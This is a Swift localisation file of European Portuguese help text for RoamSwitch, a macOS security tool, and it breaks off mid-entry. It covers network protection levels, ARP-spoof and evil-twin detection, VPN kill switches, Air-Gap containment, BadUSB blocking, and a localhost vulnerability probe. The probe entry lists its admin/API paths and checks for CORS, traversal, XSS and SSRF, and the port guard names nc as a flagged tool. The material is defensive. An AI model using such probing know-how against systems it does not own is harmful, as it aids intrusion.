// ─────────────────────────────────────────────────────────────────────────────
// Mirrored from the RoamSwitch app source tree — RoamSwitch 2.4.23 (build 263).
// The RoamSwitch app is the source of truth. Do NOT edit this copy: changes here
// are not compiled into the shipping app and are overwritten on the next sync.
// Regenerate with ./scripts/sync-from-roamswitch.sh — see SYNC.md.
// ─────────────────────────────────────────────────────────────────────────────
import Foundation

// European Portuguese (pt-PT) content for `RoamSwitchKnowledgeBase`.
// Translated from the English source (`RoamSwitchKnowledgeBaseContent_en.swift`).
// Every entry id here must also exist in every other
// `RoamSwitchKnowledgeBaseContent_<lang>.swift` file.
extension RoamSwitchKnowledgeBase {
    static func labelsPtPT() -> MarkdownLabels {
        return MarkdownLabels(
            featuresTitle: "Especificação completa de funcionalidades e arquitetura do RoamSwitch",
            featuresIntro: "Como funciona cada funcionalidade de segurança do RoamSwitch, com as suas predefinições e limitações.",
            alertsTitle: "Catálogo de alertas e notificações do RoamSwitch",
            alertsIntro: "Todos os avisos de notificação, alertas e janelas de emergência mostrados pelo RoamSwitch, com a respetiva causa, a defesa automática acionada e as ações recomendadas passo a passo.",
            settingsTitle: "Guia de definições e funcionamento do RoamSwitch",
            settingsIntro: "Instruções passo a passo para cada definição, interruptor, lista de permissões e política do RoamSwitch.",
            troubleshootingTitle: "Resolução de problemas e perguntas frequentes do RoamSwitch",
            troubleshootingIntro: "Respostas oficiais sobre perguntas frequentes, permissões e aprovações, configuração do Homebrew / ClamAV / blueutil, falsos positivos e o design de privacidade.",
            summary: "Resumo",
            overview: "Descrição geral",
            detailsHeading: "Detalhes e causas",
            adviceHeading: "O que fazer",
            recommendation: "Recomendação",
            bestPractice: "Boa prática",
            advice: "Conselho"
        )
    }

    static func contentPtPT() -> [LocalizedEntry] {
        var list: [LocalizedEntry] = []
        list.append(contentsOf: featuresPtPTNetwork())
        list.append(contentsOf: featuresPtPTMalware())
        list.append(contentsOf: featuresPtPTAudit())
        list.append(contentsOf: alertsPtPTNetwork())
        list.append(contentsOf: alertsPtPTMalware())
        list.append(contentsOf: settingsPtPT())
        list.append(contentsOf: troubleshootingPtPTSetup())
        list.append(contentsOf: troubleshootingPtPTOperation())
        return list
    }

    // MARK: - Features: network & devices

    private static func featuresPtPTNetwork() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "feat_network_autoswitch",
                title: "Comutação automática da segurança de rede e filtro de pacotes PF (3 níveis)",
                summary: "Compara o endereço MAC da gateway da rede atual com as suas redes registadas e aplica automaticamente o nível de proteção dessa rede. As redes não registadas recebem o nível de Proteção predefinida em viagem (inicialmente Bloqueio máximo). Disponível na edição gratuita.",
                details: """
                • 🟢 Confiável (Aberta - Desbloqueada): por exemplo em casa. Firewall desligada; serviços de partilha (SSH / SMB / Partilha de ecrã) e AirDrop permitidos.
                • 🟡 Proteção padrão (Firewall e furtividade): por exemplo no trabalho ou em partilha de ligação. A firewall do macOS bloqueia todas as ligações recebidas e o modo furtivo está ativado. Não responde a pings (pedidos de eco ICMP) vindos de fora, exceto pelo túnel do Tailscale. Ao contrário do bloqueio máximo, a partilha de ficheiros, a partilha de ecrã e o início de sessão remoto (SSH) continuam ativos, mas nenhum outro dispositivo os consegue usar. Defina uma rede como 🟢 Confiável se quiser aceitar ligações ou responder a ping nela.
                • 🔴 Bloqueio máximo (Partilha bloqueada e AirDrop desligados): cafés, Wi-Fi público, redes não registadas. Todo o tráfego de entrada é bloqueado, as ligações de entrada à Partilha de ficheiros e à Partilha de ecrã são recusadas (os serviços continuam ativos) e o AirDrop é desativado. Não responde a pings (pedidos de eco ICMP) vindos de fora, exceto pelo túnel do Tailscale. O início de sessão remoto (SSH) continua ativo; a firewall recusa as ligações vindas de outros computadores.
                • Como decide: quando a rede muda, o endereço MAC da gateway é lido e comparado com as redes registadas. Eventos de caminho que não alteram a gateway (renovação DHCP, roaming Wi-Fi) não desencadeiam uma reavaliação completa.
                • Internamente: o auxiliar privilegiado `RoamSwitchHelper` (via XPC) gere uma âncora `pfctl` dedicada, pelo que os pacotes são descartados ao nível do kernel.
                • Substituição manual: em Substituição manual pode escolher, por nível, Até desligar da rede (Recomendado), Durante 1 hora, Durante 4 horas, ou Até ser desativado manualmente (ver set_manual_override).
                • Redução conforme o estado deste Mac (Pro, ativada por predefinição): mesmo numa rede registada como «Confiável (Aberta)», o nível mantém-se em «Proteção padrão» enquanto houver um indício de comprometimento deste Mac registado. Um indício é um registo de gravidade high ou superior de ransomware (ficheiros isco, entropia), da ameaça em execução ligada ao XProtect, de honeytokens de credenciais, de credenciais do navegador, de shells reversos, do gravador de execução de processos ou de entradas de arranque automático (LaunchAgent/Daemon, ficheiros de arranque do shell, etc.), ocorrido nas últimas 6 horas (a janela ajusta-se de 1 a 72 horas com `defaults write com.tetsuharu.RoamSwitch RoamSwitch.DevicePosture.WindowHours -int N`). Um registo que uma pessoa fechou com «libertar» ou «permitir» não conta. Também não contam os registos de ARP, de definições de rede, de força bruta SSH, de anomalia de portas e de ClickFix, porque não são um comprometimento deste Mac. O nível só desce até «Proteção padrão», nunca para bloqueio máximo; uma substituição manual e um Air-Gap não são alterados. Reavalia-se de minuto a minuto e sempre que se acrescenta um registo, e há um aviso ao descer e outro ao repor. «Verificado (repor a confiança)» no menu ignora todos os indícios anteriores a esse momento e repõe o nível de imediato. Desativa-se em «Manter as redes de confiança em «Proteção padrão» se houver indícios de comprometimento (Pro)» no menu.
                • Aviso da mudança: quando o nível de proteção muda (definido manualmente, bloqueio máximo incluído), uma notificação indica o nível anterior e o novo e o motivo (manual, rede registada, rede não registada, sem rede), e fica no histórico de notificações. Voltar a aplicar o mesmo nível, e o primeiro nível após o arranque, não geram nenhuma. A redução e a reposição conforme o estado deste Mac têm a sua própria notificação, acima.
                """,
                recommendation: "Registe a sua casa e outros escritórios seguros através de «Registar rede atual», e deixe que o Bloqueio máximo se aplique automaticamente em qualquer outro lugar."
            ),
            LocalizedEntry(
                id: "feat_network_history_guard",
                title: "Aprendizagem do histórico de rede e deteção de gémeo maligno (Wi-Fi semelhante) (Pro)",
                summary: "Aprende, apenas neste Mac, que endereços MAC de gateway cada SSID Wi-Fi já usou, e avisa de um possível gémeo maligno (ponto de acesso falso) quando entra numa SSID desconhecida cujo nome se assemelha de forma suspeita a uma rede já usada.",
                details: """
                • O que é aprendido: para cada SSID, os endereços MAC de gateway observados (até 8 por SSID, para Wi-Fi em malha), guardados em `~/Library/Application Support/RoamSwitch/network_history.json`. Até 200 SSID, removendo primeiro os mais antigos. Nada é enviado para fora do dispositivo.
                • Teste de semelhança: distância de edição (Levenshtein) sem distinção entre maiúsculas e minúsculas. Nomes com menos de 6 carateres estão isentos, e a distância permitida aumenta lentamente com o comprimento (1 a 2 carateres), pelo que SSID genéricas comuns como «ASUS» ou «TP-Link_5G» que coincidam por acaso nunca acionam isto.
                • Controlo de falsos positivos: o mesmo hardware de gateway a difundir uma segunda SSID (rede de convidados, router renomeado) não é assinalado. Uma SSID conhecida observada com um novo MAC de gateway (router substituído) é registada mas nunca alerta sozinha.
                • Enquanto é detetada falsificação de ARP, a observação é ignorada para que o MAC de um atacante nunca seja aprendido como legítimo.
                • O aviso é um alerta em tempo real, enviado na versão Pro. O histórico aprendido está disponível através da ferramenta MCP `get_network_history`.
                • O macOS não fornece o nome da rede Wi-Fi (SSID) a uma app sem a permissão dos Serviços de Localização. Sem o nome, a deteção de pontos de acesso falsos com nome parecido não funciona. O menu mostra «ligado (nome indisponível)» e o tipo de cifragem continua a ser verificado sem o nome. O item do menu explica o motivo e, se quiser, permite pedir a permissão dos Serviços de Localização (o RoamSwitch não lê a localização do Mac).
                """,
                recommendation: "Se receber este aviso, não introduza credenciais nesse Wi-Fi e confirme o verdadeiro nome e localização da rede. Um túnel VPN (feat_vpn_tunnel) é a contramedida mais fiável."
            ),
            LocalizedEntry(
                id: "feat_arp_spoof_guard",
                title: "Deteção de falsificação ARP (personificação na rede) e bloqueio automático (Pro)",
                summary: "Deteta a falsificação ARP, em que um atacante na mesma rede se faz passar pelo router para escutar ou adulterar o tráfego (ataque intermediário). Em redes com Bloqueio máximo, corta a rede de imediato; noutros níveis, apenas notifica e deixa a decisão a seu cargo.",
                details: """
                • Deteção: o IP da gateway predefinida mantém-se igual enquanto o seu endereço MAC muda subitamente. Além dos eventos de mudança de rede, uma sondagem dedicada a cada 15 segundos também deteta ataques que começam a meio de uma sessão.
                • Resposta: numa rede com Bloqueio máximo, contenção Air-Gap imediata (feat_airgap_containment). Em redes Confiáveis ou Equilibradas, apenas notificação, podendo acionar a contenção a partir de «Monitor de portas e dispositivos» com «Falsificação ARP detetada — cortar toda a rede agora». Isto evita ativações falsas por reinícios do router ou roaming em malha, e impede que um único pacote ARP falsificado seja usado como arma para provocar um corte autoinfligido.
                • Predefinição: a opção de menu «Bloqueio automático ao detetar ARP spoofing (personificação na rede) (Pro)» é ativada automaticamente na primeira ativação de uma licença Pro (set_pro_default_guards).
                • Papel: esta é a resposta posterior ao facto. A prevenção é feita pela fixação ARP/NDP da gateway (feat_gateway_arp_lock) e pelo túnel VPN (feat_vpn_tunnel).
                • Os incidentes são registados na linha temporal de incidentes (feat_containment_incident_timeline) como MITRE ATT&CK T1557.
                """,
                recommendation: "Mantenha-a ativa. Para uma proteção MITM mais forte, adicione o túnel VPN; para prevenção sem infraestrutura adicional, adicione a fixação ARP/NDP da gateway."
            ),
            LocalizedEntry(
                id: "feat_gateway_arp_lock",
                title: "Fixação ARP/NDP da gateway (Preventivo) (Pro)",
                summary: "Ao entrar numa rede não fiável, fixa os endereços MAC da gateway, do router IPv6 e de qualquer servidor DNS no mesmo enlace como entradas estáticas na cache de vizinhos, evitando ataques intermediários por falsificação ARP/NDP antes de começarem. Desativado por predefinição.",
                details: """
                • Ativação: «Monitor de portas e dispositivos» → «Fixar ARP/NDP do gateway em redes não fiáveis (preventivo) (Pro)».
                • Funcionamento: ao ligar, os endereços MAC atuais são lidos e o auxiliar fixa-os como entradas permanentes com `arp -s` / `ndp -s`. O kernel passa depois a ignorar respostas ARP falsificadas e anúncios de vizinhos para esses IP.
                • Âmbito: apenas estes três tipos de entradas. Nada é fixado em redes Confiáveis (abertas), pelo que reiniciar o router de casa nunca quebra a ligação. As fixações são limpas e recriadas em cada mudança de rede.
                • Limitação (confiança na primeira utilização): confia-se no primeiro MAC observado, pelo que um atacante já presente antes da sua ligação poderia conseguir que o seu próprio MAC fosse fixado. Se não puder aceitar esse pressuposto, use o túnel VPN.
                • Refletido no item «Fixação ARP da gateway (defesa preventiva contra MITM)» da auditoria de segurança do Mac.
                """,
                recommendation: "Uma boa defesa MITM leve quando uma VPN não é prática. Pode ser combinada com o túnel VPN (a VPN é a defesa principal, isto um complemento)."
            ),
            LocalizedEntry(
                id: "feat_vpn_tunnel",
                title: "Túnel VPN (WireGuard / Tailscale, com kill switch) (Pro)",
                summary: "Estabelece automaticamente um túnel cifrado em redes não fiáveis para que os ataques intermediários vejam apenas texto cifrado. Escolha WireGuard (ficheiro de configuração) ou Tailscale (nó de saída) como backend. Não depende da integridade da camada 2 (ARP/NDP), tornando-o a defesa anti-MITM principal. Não requer permissão Network Extension.",
                details: """
                • Backend: «Monitor de portas e dispositivos» → «Túnel VPN (anti-MITM em redes não fiáveis) (Pro)» → «Backend», depois escolha WireGuard ou Tailscale. Apenas o backend selecionado funciona.
                • WireGuard: requer `wireguard-tools` do Homebrew (`brew install wireguard-tools`). Importe uma configuração com «Importar configuração WireGuard (.conf)…». Fornece você a configuração (Mullvad, IVPN, Proton VPN, um servidor próprio, a sua entidade patronal); o RoamSwitch não fornece servidores VPN.
                • Kill switch do WireGuard: o pf aplica «block drop all» com exceções apenas para lo, a interface do túnel, o handshake UDP com o ponto final, DHCP e ICMP. Nada é exposto em texto simples enquanto o túnel está inativo.
                • `DNS` no ficheiro de configuração: se estiver definido, é usado esse DNS enquanto a VPN está ligada e não o DNS seguro da proteção contra ameaças DNS. Ao desligar, o DNS volta automaticamente ao que está definido na proteção contra ameaças DNS. Com uma configuração sem `DNS`, o DNS seguro continua em uso.
                • Tailscale: para quem já usa Tailscale. O RoamSwitch não o instala nem inicia sessão; lê `tailscale status` e executa `tailscale set --exit-node=<nó>`. É necessário um nó de saída (todo o tráfego passa por ele). Um nó de saída offline é mostrado na linha de estado. Se parar enquanto está em uso, é notificado uma vez e a VPN não é desligada. Se foi retirado por estar offline, o RoamSwitch volta a ligar automaticamente quando ele estiver online.
                • Só se pode usar a CLI do Tailscale do Homebrew: `brew install tailscale` → `sudo tailscaled install-system-daemon` → `sudo tailscale up`. As apps do Tailscale (a versão da App Store e a app do site do Tailscale) não podem ser controladas com `tailscale set` a partir de fora da app; nesse caso, escolha o nó de saída na app Tailscale, e o RoamSwitch trata apenas da apresentação do estado e do kill switch.
                • Kill switch do Tailscale (desligado por predefinição, opcional): o pf deixa passar apenas lo, a utun do Tailscale, o CGNAT 100.64.0.0/10, DNS, STUN 3478, 41641, TCP 443 para qualquer destino (também usado pelo DERP), DHCP e ICMP. Menos rigoroso que o do WireGuard («difícil de deixar fugas» em vez de estanque), e em algumas redes pode interferir com a conetividade do próprio Tailscale, por isso é opcional. HTTPS e DNS não são bloqueados e podem sair fora da VPN. Se usar o seu próprio servidor Headscale, configure-o para escutar na porta 443. Com outra porta, o Tailscale deixa de conseguir ligar-se se for reiniciado com o kill switch ativo. Nesse caso, escolha «Desligar» e volte a ligar.
                • Automático: o túnel/nó de saída ativa-se em redes não fiáveis e desativa-se em redes fiáveis. Depois de escolher “Desligar”, o WireGuard fica parado até mudar de rede ou escolher “Ligar agora”. Se a licença deixar de ser válida, o túnel e o kill switch são desligados, com uma notificação, quando muda de rede ou escolhe “Desligar”. Ao desativar a licença, a VPN ligada pelo RoamSwitch e o kill switch são desligados de imediato.
                """,
                recommendation: "A proteção mais eficaz se usar frequentemente Wi-Fi público. Utilizadores de Tailscale: instale a CLI e escolha o backend Tailscale mais um nó de saída. Caso contrário, `brew install wireguard-tools` com o ficheiro `.conf` do seu fornecedor VPN é o caminho mais simples."
            ),
            LocalizedEntry(
                id: "feat_airgap_containment",
                title: "Contenção de emergência Air-Gap (corte total da rede, Wi-Fi desligado, rede de segurança de restauro automático)",
                summary: "A contenção de emergência partilhada usada quando é detetada uma ameaça grave (ransomware, deteção de malware pelo XProtect, falsificação de ARP, ClickFix). Bloqueia todo o tráfego de entrada e de saída. Também corta as ligações que já estavam abertas. Nos disparadores de baixa confiança (como o ClickFix), a rede regressa automaticamente no máximo em 10 minutos, mesmo após uma falha ou reinício. Os disparadores de alta confiança (ficheiro isco de ransomware, deteção do XProtect, falsificação de ARP numa rede de Bloqueio máximo, contenção ARP iniciada com «Cortar toda a rede agora» a partir do aviso de falsificação) nunca voltam a abrir sozinhos: após até 1 hora de corte total passam para um modo degradado que continua a bloquear novas ligações de saída.",
                details: """
                • Como: o auxiliar privilegiado carrega o pf com «block drop all» (exceto o loopback) e volta a lê-lo para confirmar. O tráfego de saída também é cortado, o que impede a exfiltração de chaves ou dados para um servidor C2. Se a aplicação falhar, são feitas até 3 novas tentativas (8 segundos de tempo limite cada); se continuar a falhar, mostra «Falha no corte automático da rede» e pede para desligar manualmente. Nunca afirma um isolamento que não seja real.
                • Wi-Fi desligado: o pf apenas descarta pacotes enquanto o adaptador permanece associado, pelo que a contenção por falsificação ARP, ransomware e XProtect também desliga o próprio Wi-Fi através do `networksetup` (ligado por predefinição; definição interna `RoamSwitch.AirGapAutoWiFiKillEnabled`). A contenção por ClickFix não desliga o Wi-Fi.
                • Libertação: libertar a partir da janela de emergência ou da notificação remove o bloqueio do pf e volta a ligar o Wi-Fi. O item da barra de menus «Levantar isolamento Air-Gap» está sempre disponível, também na versão gratuita e mesmo que uma licença Pro expire a meio do incidente. Os avisos sobre o estado do isolamento (iniciado, degradado, levantado, falhado) também chegam aos utilizadores gratuitos; os alertas de deteção continuam a ser Pro.
                • Rede de segurança: se ninguém a libertar (incluindo após uma falha da app ou um reinício do Mac), um temporizador do lado do auxiliar atua conforme a confiança do disparador. Confiança baixa (ClickFix, heurísticas genéricas, um Air-Gap manual simples sem aviso): o Air-Gap é libertado à força ao fim de 10 minutos e o Wi-Fi é restaurado. Confiança alta (ficheiro isco de ransomware, deteção do XProtect, falsificação de ARP numa rede de Bloqueio máximo, contenção ARP iniciada com «Cortar toda a rede agora» a partir do aviso de falsificação): Air-Gap total até 1 hora e depois um modo degradado. No modo degradado as novas ligações de saída (exceto DHCP) continuam bloqueadas, mas o Wi-Fi volta a ligar-se para poder ver em que rede está; nunca abre por temporizador. O isolamento por um ficheiro isco de ransomware ou uma deteção do XProtect mantém-se até o libertar. O isolamento por falsificação de ARP termina quando o libertar ou uma nova verificação confirmar que a causa desapareceu. A nova verificação começa cerca de 10 minutos após o corte total e, se a causa se confirmar desaparecida, levanta o isolamento sem esperar pelo limite de 1 hora (como na edição Linux); enquanto o rádio Wi-Fi está desligado não é possível ler a cache ARP, pelo que a verificação ocorre quando o modo reduzido volta a ligar o rádio. Na contenção ARP, a nova verificação lê a cache ARP (só enquanto falta a entrada do gateway, envia antes um pedido ARP na ligação, que o isolamento não bloqueia por não ser tráfego IP) e só considera a causa desaparecida se o MAC de confiança do gateway surgir em 3 verificações consecutivas ao longo de, pelo menos, 60 segundos (outro MAC, uma entrada em falta ou incompleta, um MAC duplicado ou uma cache ilegível recomeçam a contagem). As ligações já abertas são cortadas quando o Air-Gap é ativado e de novo ao passar para o modo degradado.
                • Porta de arranque: logo após o arranque, até a app aplicar a sua política, está em vigor uma porta pf que nega por predefinição; liberta-se sozinha ao fim de 90 segundos no máximo.
                """,
                recommendation: "Quando a contenção for acionada, leia primeiro a notificação, feche as apps suspeitas e execute uma análise antes de a libertar. Se souber que se trata de um falso positivo, liberte-a de imediato."
            ),
            LocalizedEntry(
                id: "feat_port_anomaly_guard",
                title: "Bloqueio automático de portas de escuta desconhecidas e isolamento de servidores de desenvolvimento (Pro)",
                summary: "Monitoriza todas as portas TCP em escuta e, quando um executável que antes não estava exposto começa subitamente a escutar em 0.0.0.0, bloqueia o acesso a essa porta a partir da LAN. Servidores de desenvolvimento e servidores de IA locais também podem ser isolados para 127.0.0.1 com um clique.",
                details: """
                • Monitorização: as portas em escuta são analisadas a cada 2 segundos (a cada 5 segundos quando a libproc não devolve nada e a análise recorre ao lsof). A identidade é o caminho do executável, pelo que uma app conhecida que apenas muda de número de porta não aciona isto. O estado imediatamente após a ativação é capturado como referência.
                • Bloqueio automático: quando um executável desconhecido começa a expor uma porta, o pf bloqueia apenas o acesso externo (o próprio Mac e o localhost podem continuar a usá-la). Isto deteta uma backdoor implantada por um exploit de dia zero sem conhecer a família de malware.
                • Excluídos: daemons do sistema assinados pela Apple em `/System/Library` ou `/usr/libexec` (por exemplo, o rapportd, necessário para Handoff, AirPlay, AirDrop). Ferramentas genéricas em `/usr/bin`, como `/usr/bin/python3` ou `/usr/bin/nc`, são mesmo assim assinaladas.
                • Serviços de risco: identifica serviços frequentemente expostos sem autenticação, como Redis (6379), MongoDB (27017), Memcached (11211), Elasticsearch (9200), VNC (5900), e servidores de IA locais como Ollama (11434), LM Studio (1234), Gradio (7860) e vLLM (8000).
                • Isolamento de servidores de desenvolvimento: abra a porta em «Portas expostas publicamente» e escolha «🛡️ Auditoria de segurança da porta…» → «Isolar porta» para a restringir a 127.0.0.1 (Pro).
                • Falsos positivos: permita de forma permanente com o botão «Permitir» da notificação ou a partir do ecrã de auditoria de portas. Desativar esta proteção (ou uma licença expirada) liberta todos os bloqueios que criou.
                • Remoção automática: Quando uma porta bloqueada automaticamente é vista duas vezes seguidas a escutar apenas em 127.0.0.1 (só esta máquina), o bloqueio é removido automaticamente e registado no histórico de notificações. Se for exposta de novo à rede, é bloqueada outra vez. Uma porta bloqueada à mão nunca é removida.
                • Predefinição: ativa-se automaticamente na primeira ativação da Pro. O histórico de incidentes está disponível através da ferramenta MCP `get_port_anomaly_incidents`.
                """,
                recommendation: "Vincule os seus servidores de desenvolvimento e LLM locais a `127.0.0.1` (por exemplo, `OLLAMA_HOST=127.0.0.1 ollama serve`, `npm run dev -- -H 127.0.0.1`)."
            ),
            LocalizedEntry(
                id: "feat_active_vuln_scan",
                title: "Verificação ativa de vulnerabilidades — desligada por predefinição",
                summary: "Para os serviços detetados neste próprio Mac (127.0.0.1), verifica com sondas mínimas de leitura se respondem realmente sem autenticação. Desligada por predefinição; requer ativação explícita e confirmação em cada execução.",
                details: """
                • Ativação: «Monitor de portas e dispositivos» → «Verificação ativa de vulnerabilidades». Isto apenas desbloqueia o botão «Executar verificação ativa» no ecrã de auditoria de portas; não envia nada por iniciativa própria, e cada execução pergunta primeiro «Enviar o pedido de verificação?».
                • Apenas para 127.0.0.1: nunca é enviado nada para outro anfitrião.
                • Acesso não autenticado: sondas únicas, com tempo limite curto e não destrutivas, para Redis (PING), Memcached (stats) e MongoDB (listDatabases).
                • Servidores de desenvolvimento genéricos: verifica configuração incorreta de CORS (Origin refletido com credenciais), travessia de caminhos, redirecionamentos abertos, XSS refletido (é enviada por GET uma cadeia inofensiva sem script para ver se é escrita na página sem escape) e SSRF (um servidor que obtém um URL que lhe é passado, mesmo um que aponte para uma porta em escuta nossa nesta máquina).
                • Correspondência com CVE conhecidas: para Redis / Memcached acessíveis sem autenticação, a versão é lida com uma consulta não destrutiva e comparada com intervalos de versão de CVE conhecidas. Não são enviadas cargas de exploração.
                • Para as portas dos servidores de desenvolvimento (127.0.0.1), verifica também se alguma página de administração ou API responde sem início de sessão (sonda webvuln-unauth-admin). Sem cookie nem credenciais, envia um GET a cada um de 7 caminhos fixos (/admin, /api/admin, /api/users, /api/v1/users, /api/v1/user, /actuator/env, /swagger-ui/index.html) e só reporta quando a resposta é 200 e contém dados (uma matriz JSON não vazia, um objeto JSON que não é um erro, uma página HTML com uma tabela de utilizadores ou o Swagger UI). Não se reporta uma página de início de sessão, um redirecionamento, uma casca de SPA nem {"error":"unauthorized"}. Nunca tenta iniciar sessão, nunca adivinha e nunca faz fuzzing. Os efeitos secundários declarados são rastos nos registos do alvo e vários pedidos. Serve para encontrar aplicações que só escondem um menu no navegador e não verificam a autorização no servidor.
                • Também disponível como a ferramenta MCP `run_active_vuln_scan` (as suas sondas vão apenas para localhost).
                • No resultado da ferramenta MCP, uma deteção cuja verificação foi considerada sem problemas numa execução anterior traz `previouslySafeAt` (a hora dessa execução). Não prova que uma correção foi desfeita, porque outro programa na mesma porta aparece da mesma forma.
                """,
                recommendation: "Ative-a apenas quando quiser confirmar se o Redis, o Docker, um LLM local ou algo semelhante em execução no seu próprio Mac está mesmo acessível sem autenticação."
            ),
            LocalizedEntry(
                id: "feat_nmap_nse",
                title: "Varrimento complementar nmap NSE (camada adicional para a verificação ativa de vulnerabilidades)",
                summary: "Quando a verificação ativa de vulnerabilidades também está ativada, executa os scripts NSE da categoria «safe» do nmap instalado no sistema contra as portas expostas para acrescentar cobertura de protocolos que as próprias sondas deste produto não têm (chaves de anfitrião SSH, banners SMTP, etc.). O resultado é o próprio julgamento do nmap, não reverificado de forma independente por este produto.",
                details: """
                • Incluído automaticamente: é executado automaticamente sempre que a «Verificação ativa de vulnerabilidades (verificação ativa de acessibilidade)» estiver ativada, sem uma definição separada para isso. O nmap nunca é instalado automaticamente — isto só tem efeito se já estiver instalado no sistema (por exemplo, via Homebrew); caso contrário, não faz nada.
                • Seleção de scripts: `safe and not broadcast and not external`. A categoria «safe» sozinha não é suficiente — os scripts `broadcast` consultam toda a LAN via multicast/difusão, não apenas o anfitrião-alvo, e os scripts `external` (por exemplo, `vulners.nse`) enviam efetivamente o serviço/versão detetados a terceiros, como o vulners.com. Ambos contrariam o princípio de design deste produto de tocar apenas em 127.0.0.1 e nunca em qualquer outro anfitrião ou servidor externo, pelo que são excluídos.
                • Tempo limite: 15 segundos por script (`--script-timeout 15s`). Alguns scripts «safe» podem correr indefinidamente contra APIs HTTP não padrão, privando outras portas de resultados sem este limite.
                • Âmbito: as mesmas portas já confirmadas como abertas que a própria verificação ativa de vulnerabilidades utiliza.
                """,
                recommendation: "Trate os resultados do nmap como informação de referência — reveja o conteúdo e aja apenas se for realmente relevante."
            ),
            LocalizedEntry(
                id: "feat_usb_keyboard_guard",
                title: "Proteção física da porta contra USB não autorizado / BadUSB (Aprovação de teclado e análise do ritmo de digitação) (Pro)",
                summary: "Quando é ligado um teclado USB desconhecido ou um cabo modificado (Rubber Ducky, O.MG Cable, Flipper Zero e semelhantes), as teclas premidas nesse dispositivo são bloqueadas até o aprovar, impedindo a injeção automatizada de comandos. Também analisa os intervalos entre teclas e avisa quando parecem ser guionizados.",
                details: """
                • Deteção: o IOHIDManager identifica novos teclados em tempo real. O teclado incorporado é confiado automaticamente.
                • Bloqueio: o dispositivo não aprovado é tomado de forma exclusiva (seize do IOHIDDevice), pelo que apenas as teclas desse dispositivo deixam de chegar ao sistema; os outros teclados continuam a funcionar. Só quando a tomada exclusiva falha é que se recorre a um bloqueio via CGEventTap, que usa a permissão de Acessibilidade.
                • Aprovação: uma janela em primeiro plano oferece «Confiar e permitir» ou «Rejeitar e manter bloqueado». Os teclados permitidos são adicionados à lista de permissões.
                • Análise do ritmo de digitação: enquanto bloqueado, os intervalos entre teclas do dispositivo continuam a ser medidos. Após pelo menos 5 intervalos, uma média de 12 ms ou menos, ou de 45 ms ou menos com uma uniformidade muito elevada (coeficiente de variação de 0,35 ou inferior), gera um aviso de «apresenta sinais de digitação guionizada». Isto capta uma velocidade e regularidade mecânicas que nenhum humano produz, apenas como prova adicional; não altera a decisão de bloqueio.
                • Desligada por predefinição. Ative-a com «Monitor de portas e dispositivos» → «Proteção física da porta contra USB não autorizado / BadUSB (Pro)»; faça a gestão da lista de permissões em «Definições de proteção USB / BadUSB…». Ao ativá-la, o macOS pede a permissão «Monitorização de Entrada». Sem ela, um teclado recém-ligado não é detetado.
                """,
                recommendation: "Se usar teclados externos, registe apenas os que ligou você mesmo com «Confiar e permitir». Rejeite e desligue sempre um dispositivo que acione o aviso de digitação guionizada."
            ),
            LocalizedEntry(
                id: "feat_usb_storage_guard",
                title: "Bloqueio automático de armazenamento USB não autorizado e verificação automática com ClamAV (Pro)",
                summary: "Uma unidade USB ou disco externo que não conste na lista de permissões não é montado até responder se o quer permitir ou ejetar (se a extensão do sistema não estiver em execução, é montado só de leitura). Os dispositivos permitidos podem ser usados com a permissão configurada assim que são ligados e são verificados com o ClamAV em segundo plano.",
                details: """
                • Monitorização: o DiskArbitration deteta instantaneamente as montagens de volumes externos/amovíveis.
                • Dispositivos não registados: uma caixa de diálogo oferece «Permitir leitura/escrita», «Permitir só de leitura» ou «Ejetar». O dispositivo não é montado até responder (se a extensão do sistema não estiver em execução, volta a ser montado só de leitura). Ejetar desmonta e ejeta de imediato.
                • Dispositivos permitidos: a permissão da lista de permissões (Só de leitura / Leitura/escrita) é aplicada assim que o dispositivo é ligado, e a verificação ClamAV é executada em segundo plano enquanto continua utilizável. Só um dispositivo cuja identidade de hardware difere da permitida fica só de leitura até a verificação terminar.
                • Infeção: se for encontrado malware, o volume é ejetado automaticamente e é enviado um alerta urgente.
                • Unidades reformatadas: se o UUID do volume mudar mas a identidade do hardware, incluindo o número de série, corresponder, a aprovação é mantida (o ID de fabricante/produto por si só nunca conta como correspondência).
                • Âmbito: cobre a exfiltração de dados e as cargas maliciosas via armazenamento. Os dispositivos BadUSB do tipo HID que se fazem passar por teclados são geridos por feat_usb_keyboard_guard.
                """,
                recommendation: "Adicione à lista de permissões apenas as unidades USB que usa para trabalho, e prefira a permissão Só de leitura em Macs que lidam com dados sensíveis."
            ),
            LocalizedEntry(
                id: "feat_bluetooth_guard",
                title: "Desativação automática do Bluetooth em redes não fiáveis (Pro)",
                summary: "Ao entrar numa rede em viagem onde se aplica o Bloqueio máximo, o Bluetooth é desligado automaticamente para reduzir a exposição a emparelhamentos não solicitados e ataques BLE, e restaurado ao voltar a uma rede fiável.",
                details: """
                • Ferramenta: o macOS não oferece uma API pública para ligar/desligar a alimentação do Bluetooth, pelo que o RoamSwitch usa a ferramenta open source do Homebrew `blueutil` (`brew install blueutil`). Se estiver em falta, o menu mostra instruções de instalação.
                • Restauro: o Bluetooth só volta a ligar-se numa rede fiável se estivesse ligado imediatamente antes de o RoamSwitch o desligar; uma escolha feita por si em viagem não é anulada.
                • Desligada por predefinição: muitas pessoas usam AirPods e semelhantes em cafés, pelo que cortar o áudio silenciosamente não seria bem recebido. Opcional.
                • Se o blueutil deixar de ser encontrado mais tarde, a proteção não faz nada. O menu mostra «o blueutil não foi encontrado, por isso está parada» e é enviada uma notificação.
                """,
                recommendation: "Se não usar acessórios Bluetooth em viagem, ative-a para evitar a deteção por rádio e os emparelhamentos não solicitados."
            ),
            LocalizedEntry(
                id: "feat_beacon_periodicity_watch",
                title: "Deteção de ligações periódicas (Pro, desativada por predefinição)",
                summary: "Avisa quando um programa deste Mac abre repetidamente novas ligações ao mesmo destino a intervalos quase regulares. As verificações de atualizações e os clientes de sincronização fazem-no, e também o malware que chama o seu servidor com um temporizador, pelo que o aviso diz apenas que as ligações são periódicas e não bloqueia nada. Só Pro, desativada por predefinição.",
                details: """
                • Como abrir: item de menu «Deteção de ligações periódicas (Pro)». Está desativada por predefinição, mesmo com Pro. Funciona sobre a extensão de rede do RoamSwitch (a mesma da proteção de links); sem a extensão aprovada não faz nada (`get_guard_status` mostra-a desativada, com `system_extension_not_approved` ou `system_extension_not_active`).
